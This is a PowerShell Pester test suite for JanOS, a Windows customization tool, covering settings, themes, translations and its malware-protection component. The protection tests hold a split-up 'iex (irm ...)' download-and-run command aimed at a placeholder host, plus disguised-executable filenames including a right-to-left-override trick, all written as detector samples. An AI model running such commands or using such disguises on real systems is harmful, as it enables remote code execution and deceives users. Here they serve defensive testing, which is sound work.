# Pester 5 tests for JanOS's own logic. They change nothing on the PC: every JanOS folder points to a temporary one.
# Run: Invoke-Pester .\tests
BeforeAll {
    $script:Root = Split-Path -Parent $PSScriptRoot
    $script:Temp = Join-Path ([IO.Path]::GetTempPath()) ('janos-tests-' + [Guid]::NewGuid().ToString('N').Substring(0, 8))
    New-Item -ItemType Directory -Force (Join-Path $Temp 'local'), (Join-Path $Temp 'roaming') | Out-Null
    $script:SavedEnv = @{ LOCALAPPDATA = $env:LOCALAPPDATA; APPDATA = $env:APPDATA }
    $env:LOCALAPPDATA = Join-Path $Temp 'local'
    $env:APPDATA = Join-Path $Temp 'roaming'
    . (Join-Path $Root 'src\common.ps1')
    . (Join-Path $Root 'src\images.ps1')
    . (Join-Path $Root 'src\features.ps1')
    . (Join-Path $Root 'src\protect.ps1')
    $ErrorActionPreference = 'Continue'
}

AfterAll {
    $env:LOCALAPPDATA = $SavedEnv.LOCALAPPDATA
    $env:APPDATA = $SavedEnv.APPDATA
    Remove-Item -LiteralPath $Temp -Recurse -Force -ErrorAction SilentlyContinue
}

Describe 'state files' {
    It 'keeps values through save and read' {
        $f = Join-Path $Temp 'state.json'
        Save-State @{ Look = 'Tahoe'; Count = 3; List = @('a', 'b') } $f
        $s = Read-State $f
        $s['Look'] | Should -Be 'Tahoe'
        $s['Count'] | Should -Be 3
        @($s['List']) | Should -Be @('a', 'b')
    }
    It 'reads the names of earlier versions under the new ones' {
        $f = Join-Path $Temp 'old.json'
        $old = "$($DesktopName)SettingsBefore"
        Set-Content -LiteralPath $f -Value ('{"' + $old + '":{"liquid_glass":"0"},"' + $DesktopName + 'InstalledByJanOS":true,"Skips":["' + $DesktopName + '","Icons"]}') -Encoding UTF8
        $s = Read-State $f
        $s.ContainsKey($old) | Should -BeFalse
        $s['DesktopSettingsBefore'].liquid_glass | Should -Be '0'
        $s['DesktopInstalledByJanOS'] | Should -BeTrue
        @($s['Skips']) | Should -Be @('Desktop', 'Icons')
    }
    It 'Save-Before keeps the first value' {
        $s = @{}
        Save-Before $s 'X' 1
        Save-Before $s 'X' 2
        $s['X'] | Should -Be 1
    }
}

Describe 'desktop settings file' {
    It 'sets, reads and removes keys, sorted, with a BOM' {
        Set-DesktopSettings @{ b = '2'; a = '1' }
        Get-DesktopSetting 'a' | Should -Be '1'
        Set-DesktopSettings @{ a = $null; c = '3' }
        Get-DesktopSetting 'a' | Should -BeNullOrEmpty
        [IO.File]::ReadAllLines($DesktopSettingsFile) | Should -Be @('b=2', 'c=3')
        $bytes = [IO.File]::ReadAllBytes($DesktopSettingsFile)
        $bytes[0..2] | Should -Be @(0xEF, 0xBB, 0xBF)
    }
}

Describe 'appearance by time of day' {
    It 'is light by day and dark by night' {
        $l = ConvertTo-TimeOfDay '07:00'; $d = ConvertTo-TimeOfDay '19:00'
        Get-AppearanceForTime (ConvertTo-TimeOfDay '06:59') $l $d | Should -Be 'Dark'
        Get-AppearanceForTime (ConvertTo-TimeOfDay '07:00') $l $d | Should -Be 'Light'
        Get-AppearanceForTime (ConvertTo-TimeOfDay '18:59') $l $d | Should -Be 'Light'
        Get-AppearanceForTime (ConvertTo-TimeOfDay '19:00') $l $d | Should -Be 'Dark'
    }
    It 'works when dark starts before light (night shift)' {
        $l = ConvertTo-TimeOfDay '20:00'; $d = ConvertTo-TimeOfDay '08:00'
        Get-AppearanceForTime (ConvertTo-TimeOfDay '12:00') $l $d | Should -Be 'Dark'
        Get-AppearanceForTime (ConvertTo-TimeOfDay '22:00') $l $d | Should -Be 'Light'
        Get-AppearanceForTime (ConvertTo-TimeOfDay '03:00') $l $d | Should -Be 'Light'
    }
    It 'refuses a time that is not HH:mm' {
        { ConvertTo-TimeOfDay '25:00' } | Should -Throw
        { ConvertTo-TimeOfDay '7pm' } | Should -Throw
        (ConvertTo-TimeOfDay '7:05').TotalMinutes | Should -Be 425
    }
}

Describe 'automatic look' {
    It 'is Fast only on battery' {
        Get-LookForPower $true $true | Should -Be 'Fast'
        Get-LookForPower $true $false | Should -Be 'Tahoe'
        Get-LookForPower $false $true | Should -Be 'Tahoe'
    }
}

Describe 'automatic look plugged in' {
    It 'goes back to the look you had, not always Tahoe' {
        Get-LookForPower $true $false 'GoldenGate' | Should -Be 'GoldenGate'
        Get-LookForPower $true $true 'GoldenGate' | Should -Be 'Fast'
        Get-LookForPower $false $false '' | Should -Be 'Tahoe'
        Get-LookForPower $true $false 'Fast' | Should -Be 'Tahoe'
    }
}

Describe 'versions' {
    It 'compares release versions' {
        Test-NewerVersion '1.2.0' '1.1.0' | Should -BeTrue
        Test-NewerVersion '1.10.0' '1.9.0' | Should -BeTrue
        Test-NewerVersion '1.1.0' '1.1.0' | Should -BeFalse
        Test-NewerVersion '1.0.9' '1.1.0' | Should -BeFalse
    }
}

Describe 'Mac shortcuts' {
    It 'adds only what is missing and keeps the user''s own remaps' {
        $existing = @(
            [pscustomobject]@{ originalKeys = '18;67'; newRemapKeys = '17;67' },
            [pscustomobject]@{ originalKeys = '18;70'; newRemapKeys = '91;70' }   # the user's own Alt+F
        )
        $r = Merge-KeyRemaps $existing $MacShortcuts
        $r.List.Count | Should -Be $MacShortcuts.Count
        $r.Added | Should -Not -Contain '18;67'
        $r.Added | Should -Not -Contain '18;70'
        ($r.List | Where-Object originalKeys -eq '18;70').newRemapKeys | Should -Be '91;70'
        $left = Remove-KeyRemaps $r.List $r.Added $MacShortcuts
        @($left).Count | Should -Be 2
    }
    It 'works with an empty PowerToys list' {
        $r = Merge-KeyRemaps @() $MacShortcuts
        @($r.Added).Count | Should -Be $MacShortcuts.Count
    }
}

Describe 'JanOS Protect' {
    It 'the signature list in the repository is valid and has the test file' {
        $rules = ConvertFrom-ProtectRules ([IO.File]::ReadAllText((Join-Path $Root 'rules\protect-rules.json')))
        $rules.Version | Should -BeOfType [version]
        $f = Join-Path $Temp $ProtectTestName
        [IO.File]::WriteAllText($f, $ProtectTestText, (New-Object Text.ASCIIEncoding))
        Find-ProtectMatch $f $rules | Should -Be 'JanOS.Protect.TestFile'
    }
    It 'refuses a malformed list' {
        { ConvertFrom-ProtectRules '{"version":"1.0","signatures":[{"name":"x","sha256":"nothex"}]}' } | Should -Throw
        { ConvertFrom-ProtectRules '{"signatures":[]}' } | Should -Throw
    }
    It 'does not read files that cannot run' {
        $f = Join-Path $Temp 'notes.txt'
        [IO.File]::WriteAllText($f, $ProtectTestText, (New-Object Text.ASCIIEncoding))
        Find-ProtectMatch $f (ConvertFrom-ProtectRules ([IO.File]::ReadAllText((Join-Path $Root 'rules\protect-rules.json')))) | Should -BeNullOrEmpty
    }
    It 'warns about disguised programs' {
        Get-SuspiciousReason 'C:\x\invoice.pdf.exe' | Should -Not -BeNullOrEmpty
        Get-SuspiciousReason ('C:\x\photo' + [char]0x202E + 'gpj.exe') | Should -Not -BeNullOrEmpty
        Get-SuspiciousReason 'C:\S\tool.exe' 'C:\S' | Should -Not -BeNullOrEmpty
        Get-SuspiciousReason 'C:\x\setup.exe' | Should -BeNullOrEmpty
        Get-SuspiciousReason 'C:\x\report.pdf' | Should -BeNullOrEmpty
    }
}

Describe 'files' {
    It 'makes a valid boot logo' {
        $f = Join-Path $Temp 'logo.bmp'
        New-BootBmp -Source (Join-Path $Root 'assets\boot-logo.png') -Kind builtin -Path $f -ScreenWidth 1280 -ScreenHeight 720
        Test-BootBmp $f | Should -BeTrue
    }
    It 'knows a WAV file' {
        $wav = Join-Path $Temp 'a.wav'
        $bytes = [Text.Encoding]::ASCII.GetBytes('RIFF') + [byte[]](36, 0, 0, 0) + [Text.Encoding]::ASCII.GetBytes('WAVE')
        [IO.File]::WriteAllBytes($wav, $bytes)
        Test-WavFile $wav | Should -BeTrue
        $txt = Join-Path $Temp 'b.wav'
        [IO.File]::WriteAllText($txt, 'not a sound at all')
        Test-WavFile $txt | Should -BeFalse
    }
}

Describe 'looks' {
    It 'every look sets the same keys, so switching leaves nothing behind' {
        $keys = @($Looks['Fast'].Keys | Sort-Object)
        foreach ($l in $Looks.Keys) { @($Looks[$l].Keys | Sort-Object) | Should -Be $keys }
    }
    It 'knows Golden Gate, Tahoe and Fast from the settings' {
        foreach ($l in 'GoldenGate', 'Tahoe', 'Fast') {
            Set-DesktopSettings $Looks[$l]
            Get-JanOSLook | Should -Be $l
        }
    }
}

Describe 'page watch' {
    It 'notes whether the text is on the page, or a fingerprint of the whole page' {
        Get-PageMark 'Price 10 - In stock now' 'in stock' | Should -Be 'True'
        Get-PageMark 'Price 10 - Sold out' 'in stock' | Should -Be 'False'
        Get-PageMark 'a b' '' | Should -Not -Be (Get-PageMark 'a c' '')
        Get-PageMark 'a b' '' | Should -Be (Get-PageMark 'a b' '')
    }
}

Describe 'notices for Notification Center' {
    It 'keeps each notice as one line, tabs and line breaks removed, and only the last 40 of many' {
        $file = Join-Path $UserDir 'notices.txt'
        Remove-Item -LiteralPath $file -ErrorAction SilentlyContinue
        Add-JanOSNotice 'JanOS Protect: be careful' "a`tb`r`nc"
        $line = @(Get-Content -LiteralPath $file)[0]
        ($line -split "`t").Count | Should -Be 5
        ($line -split "`t")[1] | Should -Be 'JanOS Protect'
        ($line -split "`t")[3] | Should -Be 'a b  c'
        ($line -split "`t")[4] | Should -Be 'settings:privacy'
        1..61 | ForEach-Object { Add-JanOSNotice 'Windows updates installed' "$_" }
        $all = @(Get-Content -LiteralPath $file)
        $all.Count | Should -BeLessOrEqual 60
        ($all[-1] -split "`t")[3] | Should -Be '61'
        ($all[-1] -split "`t")[1] | Should -Be 'Windows Update'
    }
}

Describe 'privacy report' {
    It 'reads the times Windows notes and skips empty ones' {
        $t = Get-Date '2026-12-01 10:00'
        ConvertFrom-FileTimeValue $t.ToFileTime() | Should -Be $t
        ConvertFrom-FileTimeValue 0 | Should -BeNullOrEmpty
    }
}

Describe 'native shield' {
    It 'moves a known file to the Recycle Bin and warns about a disguised program' {
        if (-not (Get-CSharpCompiler)) { Set-ItResult -Skipped -Because 'no C# compiler of .NET Framework 4'; return }
        $exe = Join-Path $Temp 'JanOSProtect.exe'
        $w = Join-Path $Temp 'watched'
        $pd = Join-Path $Temp 'protect'
        New-Item -ItemType Directory -Force $w, $pd | Out-Null
        & (Get-CSharpCompiler) /nologo /target:winexe "/out:$exe" /reference:Microsoft.VisualBasic.dll /reference:System.IO.Compression.dll (Join-Path $Root 'src\JanOSProtect.cs') | Out-Null
        $LASTEXITCODE | Should -Be 0
        $p = Start-Process $exe -ArgumentList ('"{0}"' -f $pd), ('"{0}"' -f (Join-Path $Root 'rules\protect-rules.json')), '-watch', ('"{0}"' -f $w) -PassThru
        $logFile = Join-Path $pd 'protect.log'
        try {
            # waits for the watcher instead of guessing how long it takes: a busy test machine can be several times
            # slower than a PC (about 2-3 s there for the steps below)
            $sw = [Diagnostics.Stopwatch]::StartNew()
            while (-not (Test-Path $logFile) -and $sw.Elapsed.TotalSeconds -lt 30) { Start-Sleep -Milliseconds 100 }
            Start-Sleep 2
            [IO.File]::WriteAllText((Join-Path $w $ProtectTestName), $ProtectTestText)
            Set-Content (Join-Path $w 'invoice.pdf.exe') 'x'
            Set-Content (Join-Path $w 'setup.exe') 'y'
            $sw.Restart()
            $log = ''
            while ($sw.Elapsed.TotalSeconds -lt 30) {
                $log = [string](Get-Content $logFile -Raw -ErrorAction SilentlyContinue)
                if (-not (Test-Path (Join-Path $w $ProtectTestName)) -and $log -match 'BLOCKED JanOS.Protect.TestFile' -and $log -match 'SUSPICIOUS .*invoice.pdf.exe') { break }
                Start-Sleep -Milliseconds 200
            }
            Test-Path (Join-Path $w $ProtectTestName) | Should -BeFalse
            Test-Path (Join-Path $w 'setup.exe') | Should -BeTrue
            $log | Should -Match 'BLOCKED JanOS.Protect.TestFile'
            $log | Should -Match 'SUSPICIOUS .*invoice.pdf.exe'
        } finally { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue }
    }

    It 'sees what a file really is, listens to Defender, and leaves an allowed file alone' {
        if (-not (Get-CSharpCompiler)) { Set-ItResult -Skipped -Because 'no C# compiler of .NET Framework 4'; return }
        $exe = Join-Path $Temp 'JanOSProtect2.exe'
        $d = Join-Path $Temp 'look'
        $pd = Join-Path $Temp 'protect2'
        New-Item -ItemType Directory -Force $d, $pd | Out-Null
        & (Get-CSharpCompiler) /nologo /target:winexe "/out:$exe" /reference:Microsoft.VisualBasic.dll /reference:System.IO.Compression.dll (Join-Path $Root 'src\JanOSProtect.cs') | Out-Null
        # stands in for Microsoft Defender's scanner: it dislikes files with "bad" in their name
        $def = Join-Path $Temp 'defender.cmd'
        Set-Content $def "@echo off`r`necho %* | %SystemRoot%\System32\find.exe `"bad`" >nul`r`nif errorlevel 1 exit /b 0`r`necho Threat                  : Test:Win32/Pretend`r`nexit /b 2" -Encoding ASCII
        function Look($name, $def = 'none') {
            $i = New-Object Diagnostics.ProcessStartInfo $exe, ('"{0}" "{1}" -defender "{2}" -check "{3}"' -f $pd, (Join-Path $Root 'rules\protect-rules.json'), $def, (Join-Path $d $name))
            $i.UseShellExecute = $false; $i.CreateNoWindow = $true; $i.RedirectStandardOutput = $true
            $p = [Diagnostics.Process]::Start($i); $o = $p.StandardOutput.ReadToEnd(); $p.WaitForExit(); $o.Trim()
        }
        Copy-Item $exe (Join-Path $d 'letter.pdf')
        Set-Content (Join-Path $d 'plain.pdf') 'MZ is not enough to be a program'
        Look 'letter.pdf' | Should -Match '^suspicious\tit is a program'
        Look 'plain.pdf' | Should -Match '^clean'
        Add-Type -AssemblyName System.IO.Compression.FileSystem
        New-Item -ItemType Directory (Join-Path $Temp 'zipped') | Out-Null
        Set-Content (Join-Path $Temp 'zipped\invoice.pdf.exe') 'x'
        [IO.Compression.ZipFile]::CreateFromDirectory((Join-Path $Temp 'zipped'), (Join-Path $d 'papers.zip'))
        Look 'papers.zip' | Should -Match '^suspicious\t.*invoice.pdf.exe'
        # a script from the internet that runs more from the internet; the same one written here is the user's own
        $line = 'ie' + 'x (ir' + 'm https://example.invalid/a)'
        Set-Content (Join-Path $d 'mine.ps1') $line
        Set-Content (Join-Path $d 'got.ps1') $line
        Set-Content (Join-Path $d 'got.ps1') "[ZoneTransfer]`r`nZoneId=3" -Stream Zone.Identifier
        Look 'mine.ps1' | Should -Match '^clean'
        Look 'got.ps1' | Should -Match '^suspicious\ta script that runs something straight from the internet'
        Set-Content (Join-Path $d 'bad.exe') 'z'
        Set-Content (Join-Path $d 'good.exe') 'y'
        Look 'good.exe' $def | Should -Match '^clean'
        Look 'bad.exe' $def | Should -Match '^malware\tTest:Win32/Pretend, Microsoft Defender'
        Set-Content (Join-Path $pd 'allowed.txt') ((Get-FileHash (Join-Path $d 'bad.exe')).Hash + ' bad.exe')
        Look 'bad.exe' $def | Should -Match '^allowed'
        Look 'nothing.exe' | Should -Match '^missing'
    }

    It 'hears at once about a new sign-in program and a changed hosts file' {
        if (-not (Get-CSharpCompiler)) { Set-ItResult -Skipped -Because 'no C# compiler of .NET Framework 4'; return }
        $exe = Join-Path $Temp 'JanOSProtect3.exe'
        $w = Join-Path $Temp 'watched3'
        $pd = Join-Path $Temp 'protect3'
        $hosts = Join-Path $Temp 'hosts-test'
        $key = 'Software\JanOSProtectTest' + $PID
        New-Item -ItemType Directory -Force $w, $pd | Out-Null
        Set-Content $hosts '127.0.0.1 localhost'
        New-Item "HKCU:\$key" -Force | Out-Null
        Set-ItemProperty "HKCU:\$key" 'Known' '"C:\Apps\Known 1.2\known.exe" /quiet'
        & (Get-CSharpCompiler) /nologo /target:winexe "/out:$exe" /reference:Microsoft.VisualBasic.dll /reference:System.IO.Compression.dll (Join-Path $Root 'src\JanOSProtect.cs') | Out-Null
        $logFile = Join-Path $pd 'protect.log'
        $p = Start-Process $exe -ArgumentList ('"{0}"' -f $pd), ('"{0}"' -f (Join-Path $Root 'rules\protect-rules.json')), '-watch', ('"{0}"' -f $w), '-signin', $key, '-hosts', ('"{0}"' -f $hosts) -PassThru
        try {
            $sw = [Diagnostics.Stopwatch]::StartNew()
            while (-not ([string](Get-Content $logFile -Raw -ErrorAction SilentlyContinue) -match 'watch started') -and $sw.Elapsed.TotalSeconds -lt 30) { Start-Sleep -Milliseconds 100 }
            Start-Sleep -Milliseconds 500
            Set-ItemProperty "HKCU:\$key" 'Known' '"C:\Apps\Known 1.3\known.exe" /quiet'
            Set-ItemProperty "HKCU:\$key" 'Stranger' 'C:\Apps\stranger.exe'
            Set-Content $hosts "127.0.0.1 localhost`r`n10.0.0.9 www.example.com`r`n127.0.0.1 my.test"
            $sw.Restart()
            $log = ''
            while ($sw.Elapsed.TotalSeconds -lt 30) {
                $log = [string](Get-Content $logFile -Raw -ErrorAction SilentlyContinue)
                if ($log -match 'Stranger' -and $log -match 'hosts file changed') { break }
                Start-Sleep -Milliseconds 200
            }
            $log | Should -Match "new sign-in program 'Stranger'"
            $log | Should -Not -Match "new sign-in program 'Known'"
            $log | Should -Match 'hosts file changed : www.example.com > 10.0.0.9'
            $log | Should -Not -Match 'my.test'
            # asleep between events
            $p.Refresh(); $cpu = $p.TotalProcessorTime.TotalMilliseconds
            Start-Sleep 2
            $p.Refresh(); $p.TotalProcessorTime.TotalMilliseconds - $cpu | Should -BeLessThan 40
        } finally {
            Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue
            Remove-Item "HKCU:\$key" -Recurse -Force -ErrorAction SilentlyContinue
        }
    }
}

Describe 'program builder' {
    It 'keeps -BeforeReplace third, so a stop step given by position still runs before a running program is replaced' {
        $names = @((Get-Command Build-JanOSProgram).ScriptBlock.Ast.Body.ParamBlock.Parameters | ForEach-Object { $_.Name.VariablePath.UserPath })
        $names[0..2] -join ',' | Should -Be 'Name,References,BeforeReplace'
    }
}

Describe 'windowless task launcher' {
    It 'runs a script with its arguments, spaces and quotes kept, and returns its exit code' {
        if (-not (Get-CSharpCompiler)) { Set-ItResult -Skipped -Because 'no C# compiler of .NET Framework 4'; return }
        $exe = Join-Path $Temp 'JanOSRun.exe'
        & (Get-CSharpCompiler) /nologo /target:winexe "/out:$exe" (Join-Path $Root 'src\JanOSRun.cs') | Out-Null
        $LASTEXITCODE | Should -Be 0
        $dir = Join-Path $Temp 'run test'
        New-Item -ItemType Directory -Force $dir | Out-Null
        $script = Join-Path $dir 'args.ps1'
        $out = Join-Path $dir 'out.txt'
        Set-Content -LiteralPath $script -Value ('$args -join "|" | Set-Content -LiteralPath "' + $out + '"; exit 7')
        $p = Start-Process $exe -ArgumentList ('"{0}"' -f $script), 'update', 'check', '-Notify', '"two words"' -PassThru -Wait
        $p.ExitCode | Should -Be 7
        (Get-Content -LiteralPath $out) | Should -Be 'update|check|-Notify|two words'
    }
}

Describe 'JanOS Desktop' {
    It 'builds, runs a preview and quits at once when asked' {
        if (-not (Get-CSharpCompiler)) { Set-ItResult -Skipped -Because 'no C# compiler of .NET Framework 4'; return }
        $src = Join-Path $Root 'src\JanOSDesktop.cs'
        # without Windows' media controls (no Now Playing), as on old Windows 10
        $out = & (Get-CSharpCompiler) /nologo /target:winexe /warn:4 /define:NOMEDIA "/out:$(Join-Path $Temp 'JanOSDesktop-nomedia.exe')" $src 2>&1
        $LASTEXITCODE | Should -Be 0
        "$out" | Should -Not -Match 'warning'
        $exe = Join-Path $Temp 'JanOSDesktop.exe'
        $refs = @(Get-JanOSDesktopReferenceList | ForEach-Object { "/reference:$_" })
        if ($refs.Count) { $refs += '/nowarn:1701,1702' } else { $refs = @('/define:NOMEDIA') }
        $out = & (Get-CSharpCompiler) /nologo /target:winexe /warn:4 "/out:$exe" @refs $src 2>&1
        $LASTEXITCODE | Should -Be 0
        "$out" | Should -Not -Match 'warning'
        $p = Start-Process $exe -ArgumentList '-preview', '60' -PassThru
        try {
            $quit = $null
            for ($i = 0; $i -lt 40 -and -not $quit -and -not $p.HasExited; $i++) {
                Start-Sleep -Milliseconds 250
                try { $quit = [Threading.EventWaitHandle]::OpenExisting('Local\JanOSDesktopPreviewQuit') } catch { $quit = $null }
            }
            $log = Join-Path $env:LOCALAPPDATA 'JanOS\desktop.log'
            $why = if (Test-Path -LiteralPath $log) { (Get-Content -LiteralPath $log -Tail 8) -join ' / ' } else { 'no desktop.log' }
            $p.HasExited | Should -BeFalse -Because "the preview should keep running ($why)"
            $quit | Should -Not -BeNullOrEmpty -Because "the preview makes its quit event ($why)"
            [void]$quit.Set()
            $p.WaitForExit(5000) | Should -BeTrue
            $p.ExitCode | Should -Be 0
        } finally { if (-not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue } }
    }

    It 'copies, duplicates, renames and moves files (Files)' {
        $exe = Join-Path $Temp 'JanOSDesktop.exe'
        if (-not (Test-Path -LiteralPath $exe)) { Set-ItResult -Skipped -Because 'JanOS Desktop was not built'; return }
        $work = [Reflection.Assembly]::Load([IO.File]::ReadAllBytes($exe)).GetType('FileWork')
        [string]$dir = Join-Path $Temp 'files'
        [string]$from = Join-Path $dir 'from'
        [string]$to = Join-Path $dir 'to'
        New-Item -ItemType Directory -Force $from, $to | Out-Null
        [string]$file = Join-Path $from 'a note.txt'
        Set-Content -LiteralPath $file -Value 'hello'
        $list = [string[]]@($file)
        $wait = { param($Done) for ($i = 0; $i -lt 100 -and -not (& $Done); $i++) { Start-Sleep -Milliseconds 100 }; & $Done }
        $work.GetMethod('CopyTo').Invoke($null, @([IntPtr]::Zero, $list, $to, $null))
        & $wait { Test-Path -LiteralPath (Join-Path $to 'a note.txt') } | Should -BeTrue -Because 'copied'
        Get-Content -LiteralPath (Join-Path $to 'a note.txt') | Should -Be 'hello'
        # into its own folder: a second file with a new name, the first one as it was
        $work.GetMethod('CopyTo').Invoke($null, @([IntPtr]::Zero, $list, $from, $null))
        & $wait { @(Get-ChildItem -LiteralPath $from).Count -eq 2 } | Should -BeTrue -Because 'duplicated'
        $work.GetMethod('NameIt').Invoke($null, @([IntPtr]::Zero, $file, 'b.txt', $null))
        & $wait { (Test-Path -LiteralPath (Join-Path $from 'b.txt')) -and -not (Test-Path -LiteralPath $file) } | Should -BeTrue -Because 'renamed'
        $work.GetMethod('MoveTo').Invoke($null, @([IntPtr]::Zero, [string[]]@(Join-Path $from 'b.txt'), $to, $null))
        & $wait { (Test-Path -LiteralPath (Join-Path $to 'b.txt')) -and -not (Test-Path -LiteralPath (Join-Path $from 'b.txt')) } | Should -BeTrue -Because 'moved'
    }

    It 'keeps its settings in desktop.txt' {
        Get-JanOSDesktopSetting 'glass' | Should -BeNullOrEmpty
        Set-JanOSDesktopSetting 'glass' '40'
        Set-JanOSDesktopSetting 'ask' 'https://example.com/?q={q}'
        Get-JanOSDesktopSetting 'glass' | Should -Be '40'
        Get-JanOSDesktopSetting 'ask' | Should -Be 'https://example.com/?q={q}'
        Set-JanOSDesktopSetting 'glass' $null
        (Get-Content -LiteralPath $JanOSDesktopSettingsFile) -match '^glass=' | Should -BeNullOrEmpty
        Get-JanOSDesktopSetting 'ask' | Should -Be 'https://example.com/?q={q}'
        Remove-Item -LiteralPath $JanOSDesktopSettingsFile
    }

    It 'is never started instead of the Mac desktop unless chosen' {
        Get-DesktopChoice | Should -Be 'mac'
        $s = Read-State $UserStateFile
        $s['DesktopChoice'] = 'janos'
        Save-State $s $UserStateFile
        try { Get-DesktopChoice | Should -Be 'janos' }
        finally { $s.Remove('DesktopChoice'); Save-State $s $UserStateFile }
    }
}

Describe 'setup wizard' {
    It 'has every text of English in every language, and English first' {
        $langs = [ordered]@{}; $cur = $null
        foreach ($line in [IO.File]::ReadAllLines((Join-Path $Root 'setup\languages.txt'), [Text.Encoding]::UTF8)) {
            $l = $line.Trim()
            if (-not $l -or $l.StartsWith('#')) { continue }
            if ($l -match '^\[(.+)\]$') { $cur = $Matches[1]; $langs[$cur] = @{}; continue }
            $i = $l.IndexOf('=')
            if ($i -gt 0) { $langs[$cur][$l.Substring(0, $i)] = $l.Substring($i + 1) }
        }
        @($langs.Keys)[0] | Should -Be 'en'
        $langs.Count | Should -BeGreaterThan 15
        $english = @($langs['en'].Keys | Where-Object { 'name', 'font', 'rtl' -notcontains $_ })
        foreach ($code in $langs.Keys) {
            $missing = @($english | Where-Object { -not $langs[$code][$_] })
            "$code missing: $($missing -join ', ')" | Should -Be "$code missing: "
            $langs[$code]['name'] | Should -Not -BeNullOrEmpty
        }
    }
    It 'has every installer message in every language, with the same {0} places' {
        $langs = [ordered]@{}; $cur = $null
        foreach ($line in [IO.File]::ReadAllLines((Join-Path $Root 'src\messages.txt'), [Text.Encoding]::UTF8)) {
            $l = $line.Trim()
            if (-not $l -or $l.StartsWith('#')) { continue }
            if ($l -match '^\[(.+)\]$') { $cur = $Matches[1]; $langs[$cur] = @{}; continue }
            $i = $l.IndexOf('=')
            if ($i -gt 0) { $langs[$cur][$l.Substring(0, $i)] = $l.Substring($i + 1) }
        }
        @($langs.Keys)[0] | Should -Be 'en'
        foreach ($code in $langs.Keys) {
            foreach ($k in $langs['en'].Keys) {
                "$code $k" | Should -Not -Be "$code $k missing" -Because ([string]$langs[$code][$k])
                $langs[$code][$k] | Should -Not -BeNullOrEmpty -Because "$code $k"
                $want = @([regex]::Matches($langs['en'][$k], '\{\d\}') | ForEach-Object { $_.Value } | Sort-Object -Unique) -join ''
                $got = @([regex]::Matches($langs[$code][$k], '\{\d\}') | ForEach-Object { $_.Value } | Sort-Object -Unique) -join ''
                "$code $k $got" | Should -Be "$code $k $want"
            }
        }
        $used = foreach ($f in 'install.ps1', 'uninstall.ps1', 'common.ps1', 'install-admin.ps1', 'uninstall-admin.ps1') {
            [regex]::Matches((Get-Content -LiteralPath (Join-Path $Root "src\$f") -Raw), "Get-Text '(\w+)'") | ForEach-Object { $_.Groups[1].Value }
        }
        foreach ($k in $used) { $langs['en'].Keys | Should -Contain $k }
    }
    It 'texts come in the language asked for, English by default' {
        Set-JanOSLanguage 'de'
        Get-Text 'q_start' | Should -Be 'Starten?'
        Get-Text 'header' '9.9' | Should -BeLike 'JanOS 9.9 *'
        Set-JanOSLanguage 'xx'
        $script:JanOSLanguage | Should -Be 'en'
        Get-Text 'q_start' | Should -Be 'Start?'
    }
    It 'leaves out only parts the installer knows' {
        $cs = Get-Content -LiteralPath (Join-Path $Root 'setup\JanOSSetup.cs') -Raw
        $names = [regex]::Matches([regex]::Match($cs, 'PartNames = \{([^}]+)\}').Groups[1].Value, '"(\w+)"') | ForEach-Object { $_.Groups[1].Value }
        @($names).Count | Should -Be 8
        $t = $null; $e = $null
        $ast = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $Root 'src\install.ps1'), [ref]$t, [ref]$e)
        $params = @($ast.ParamBlock.Parameters | ForEach-Object { $_.Name.VariablePath.UserPath })
        foreach ($n in $names) { $params | Should -Contain "Skip$n" }
        $params | Should -Contain 'Include'
    }
}
